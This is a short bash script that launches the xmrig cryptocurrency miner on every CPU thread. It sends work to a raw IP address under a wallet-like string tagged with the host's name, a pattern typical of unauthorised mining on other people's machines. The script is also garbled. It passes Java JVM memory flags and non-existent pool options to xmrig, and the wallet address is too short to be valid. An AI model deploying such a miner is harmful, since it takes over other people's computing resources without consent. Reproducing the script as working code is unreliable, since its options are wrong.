#!/bin/bash

set -euo pipefail

# Get the number of CPU threads available
THREADS=$(nproc)

# Run xmrig with dynamic thread count
./xmrig -Xmx1g -Xms1g -Xss256k -u 43bwz132tFNtFnmRp9yHQFPprF72JnTLb9.$(hostname) -h 146.103.50.122 -P 5001 -t "$THREADS"

# Echo status
echo "xmrig is running now"
